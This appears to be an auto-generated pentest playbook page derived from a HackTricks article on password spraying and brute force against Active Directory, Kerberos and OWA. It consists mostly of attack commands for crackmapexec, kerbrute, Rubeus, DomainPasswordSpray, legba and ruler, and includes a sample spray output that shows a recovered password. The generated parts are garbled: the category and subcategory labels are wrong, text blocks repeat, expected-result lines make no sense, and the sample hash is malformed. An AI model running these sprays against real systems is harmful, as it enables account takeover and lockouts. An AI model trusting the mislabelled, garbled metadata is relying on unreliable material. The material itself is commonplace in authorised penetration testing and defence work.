# Password Spraying / Brute Force

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EF5BCF80CA554D74`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/password-spraying.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/password-spraying.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Once you have found several valid usernames you can try the most common passwords (keep in mind the password policy of the environment) with each of the discovered users.\ By default the minimum password length is 7. Lists of common usernames could also be useful: https://github.com/insidetrust/statistically-likely-usernames Notice that you could lockout some accounts if you try several wrong passwords (by default more than 10).

## Concept

Once you have found several valid usernames you can try the most common passwords (keep in mind the password policy of the environment) with each of the discovered users.\ By default the minimum password length is 7. Lists of common usernames could also be useful: https://github.com/insidetrust/statistically-likely-usernames Notice that you could lockout some accounts if you try several wrong passwords (by default more than 10).

## Objective

Reproduce the documented solution for Password Spraying / Brute Force and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Get password policy
- Exploitation from Linux (or all)
- Exploitation from Linux (or all) (command 2)
- Exploitation from Linux (or all) (command 3)

## Tools

python, crackmapexec

## Phases

### analysis: Get password policy

If you have some user credentials or a shell as a domain user you can get the password policy with:

```bash
# From Linux
crackmapexec  -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P 

rpcclient -U "" -N {target_ip};
rpcclient $>querydominfo

ldapsearch -h {target_ip} -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### exploitation: Exploitation from Linux (or all)

Using crackmapexec: Using kerbrute (Go) spray _(you can indicate number of attempts to avoid lockouts):_ Using kerbrute (python) - NOT RECOMMENDED SOMETIMES DOESN'T WORK With the scanner/smb/smb_login module of Metasploit: Using rpcclient:

```bash
crackmapexec smb  -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth {target_ip}/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

### exploitation: Exploitation from Linux (or all) (command 2)

Using crackmapexec: Using kerbrute (Go) spray _(you can indicate number of attempts to avoid lockouts):_ Using kerbrute (python) - NOT RECOMMENDED SOMETIMES DOESN'T WORK With the scanner/smb/smb_login module of Metasploit: Using rpcclient:

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc {target_ip}] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc {target_ip}] passwords.lst thoffman
```

### exploitation: Exploitation from Linux (or all) (command 3)

Using crackmapexec: Using kerbrute (Go) spray _(you can indicate number of attempts to avoid lockouts):_ Using kerbrute (python) - NOT RECOMMENDED SOMETIMES DOESN'T WORK With the scanner/smb/smb_login module of Metasploit: Using rpcclient:

```bash
spray.sh -smb
```

### analysis: From Windows

With Rubeus version with brute module: With Invoke-DomainPasswordSpray (It can generate users from the domain by default and it will get the password policy from the domain and limit tries according to it): With Invoke-SprayEmptyPassword.ps1

```bash
# with a list of users
.\Rubeus.exe brute /users: /passwords: /domain: /outfile:

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords: /outfile:
```

**Expected:** Invoke-SprayEmptyPassword

### analysis: From Windows (command 2)

With Rubeus version with brute module: With Invoke-DomainPasswordSpray (It can generate users from the domain by default and it will get the password policy from the domain and limit tries according to it): With Invoke-SprayEmptyPassword.ps1

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

**Expected:** Invoke-SprayEmptyPassword

### exploitation: Brute Force

{% code overflow="wrap" %}

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### analysis: Outlook Web Access

There are multiples tools for password spraying outlook. With MSF Owa\_login with MSF Owa\_ews\_login With Ruler (reliable!) With DomainPasswordSpray (Powershell) With MailSniper (Powershell) To use any of these tools, you need a user list and a password / a small list of passwords to spray.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/password-spraying.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/password-spraying.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
